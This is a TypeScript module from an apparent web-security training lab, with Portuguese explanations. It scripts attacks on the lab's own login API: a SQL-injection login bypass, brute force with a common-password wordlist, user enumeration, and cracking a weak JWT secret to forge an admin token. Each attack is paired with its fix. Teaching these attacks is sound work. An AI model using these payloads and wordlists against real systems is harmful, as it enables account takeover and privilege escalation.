import type { AttackScript } from '../../components/ModulePage';
import { call } from '../../lib/api';
import { newAttacker } from '../../lib/attacker';
import type { LabMode } from '../../lib/lab-mode';
import { crackSecret, decodePayload, forgeToken } from '../../lib/jwt';

export const ADMIN_EMAIL = 'admin@securelab.dev';
export const VICTIM_EMAIL = 'vitima@securelab.dev';

/** Wordlist do atacante: as senhas mais usadas do mundo. */
const PASSWORD_WORDLIST = [
  '123456', 'password', '12345678', 'qwerty', '123456789', '12345', '1234', '111111', '1234567',
  'dragon', '123123', 'baseball', 'abc123', 'football', 'monkey', 'letmein', 'shadow', 'master',
  'sunshine', '666666',
];
export const JWT_SECRET_WORDLIST = ['123456', 'password', 'changeme', 'jwt', 'secret', 'supersecret', 'key'];

interface LoginBody {
  accessToken?: string;
  user?: { email: string; role: string };
  message?: string;
}

const login = (mode: LabMode, email: string, password: string) =>
  call<LoginBody>(mode, '/auth/login', { body: { email, password } });

export const authAttacks: Record<string, AttackScript> = {
  'sqli-login': {
    explain: {
      vuln: 'O login monta o SQL juntando o texto digitado. Um e-mail terminado em  \' --  transforma o resto da query (a checagem de senha) em comentário.',
      secure: 'A query usa parâmetros ($1, $2): o texto digitado nunca vira SQL. Antes disso, o zod já recusa o e-mail inválido.',
    },
    run: async (mode, log) => {
      const email = `${ADMIN_EMAIL}' --`;
      log(`POST /login  email = "${email}"  senha = "qualquer"`);
      const res = await login(mode, email, 'qualquer');
      log(`← ${res.status} ${JSON.stringify(res.body)}`);
      if (res.ok && res.body.user) {
        return { verdict: 'exploited', summary: `logado como ${res.body.user.email} (${res.body.user.role}) sem senha.` };
      }
      return { verdict: 'blocked', summary: res.body.message ?? `status ${res.status}` };
    },
  },

  'brute-force': {
    explain: {
      vuln: `Sem limite de tentativas: o atacante testa uma lista de senhas comuns contra ${VICTIM_EMAIL} até acertar.`,
      secure: 'Depois de 5 erros seguidos a conta fica bloqueada por 15 minutos, e cada IP tem no máximo 20 tentativas a cada 15 minutos.',
    },
    run: async (mode, log) => {
      for (const [i, guess] of PASSWORD_WORDLIST.entries()) {
        const res = await login(mode, VICTIM_EMAIL, guess);
        log(`#${String(i + 1).padStart(2)}  "${guess}"  → ${res.status}`);
        if (res.ok) return { verdict: 'exploited', summary: `senha descoberta na tentativa ${i + 1}: "${guess}".` };
        if (res.status === 429) {
          return { verdict: 'blocked', summary: `bloqueado na tentativa ${i + 1}: ${res.body.message ?? 'muitas tentativas'}` };
        }
      }
      return { verdict: 'blocked', summary: 'a senha não estava na wordlist.' };
    },
  },

  'user-enum': {
    explain: {
      vuln: 'As mensagens de erro são diferentes para "e-mail não cadastrado" e "senha incorreta", então o atacante descobre quem tem conta.',
      secure: 'A resposta é a mesma ("E-mail ou senha inválidos"), e o argon2 roda mesmo quando o e-mail não existe, para o tempo de resposta não entregar a diferença.',
    },
    run: async (mode, log) => {
      const a = await login(mode, VICTIM_EMAIL, 'senha-errada');
      log(`${VICTIM_EMAIL}  → ${a.status} "${a.body.message}"`);
      const b = await login(mode, 'ninguem@exemplo.com', 'senha-errada');
      log(`ninguem@exemplo.com  → ${b.status} "${b.body.message}"`);
      if (a.status === 429 || b.status === 429) {
        return { verdict: 'blocked', summary: 'limite de tentativas atingido; espere alguns minutos e tente de novo.' };
      }
      return a.status !== b.status || a.body.message !== b.body.message
        ? { verdict: 'exploited', summary: `as respostas diferem: ${VICTIM_EMAIL} existe.` }
        : { verdict: 'blocked', summary: 'respostas idênticas: não dá para saber quem tem conta.' };
    },
  },

  'jwt-weak-secret': {
    explain: {
      vuln: 'O token é assinado com o segredo "secret" e carrega o papel do usuário. Quem descobre o segredo forja "role": "admin".',
      secure: 'O segredo é longo e aleatório, o token dura 15 minutos e o papel é sempre lido do banco, nunca do token.',
    },
    run: async (mode, log) => {
      const { token } = await newAttacker(mode, log);
      log(`token obtido com uma conta comum. Payload: ${JSON.stringify(decodePayload(token))}`);
      log(`testando ${JWT_SECRET_WORDLIST.length} segredos comuns…`);
      const secret = await crackSecret(token, JWT_SECRET_WORDLIST);

      if (!secret) {
        log('nenhum segredo da wordlist bateu. Tentando forjar com "secret" mesmo assim…');
        const forged = await forgeToken(token, 'secret', { role: 'admin' });
        const me = await call(mode, '/auth/me', { token: forged });
        log(`GET /me com token forjado → ${me.status}`);
        return { verdict: 'blocked', summary: 'segredo não descoberto e token forjado recusado.' };
      }

      log(`segredo descoberto: "${secret}". Forjando token com role = "admin"…`);
      const forged = await forgeToken(token, secret, { role: 'admin' });
      const me = await call<{ role?: string }>(mode, '/auth/me', { token: forged });
      log(`GET /me → ${me.status} ${JSON.stringify(me.body)}`);
      return me.body.role === 'admin'
        ? { verdict: 'exploited', summary: 'a API aceitou o token forjado e tratou a conta como admin.' }
        : { verdict: 'blocked', summary: 'o token forjado foi recusado.' };
    },
  },

  'weak-hash': {
    explain: {
      vuln: 'As senhas são guardadas em MD5 sem salt. Se o banco vazar, as senhas comuns aparecem na hora numa tabela pronta de hashes.',
      secure: 'As senhas são guardadas com argon2id, com salt único e custo alto de memória: senhas iguais geram hashes diferentes e testar cada chute é caro.',
    },
    offlineNote: 'Este ataque precisa do banco vazado, então não roda pelo navegador. Ele é demonstrado em apps/api/tests/auth.test.ts.',
  },
};
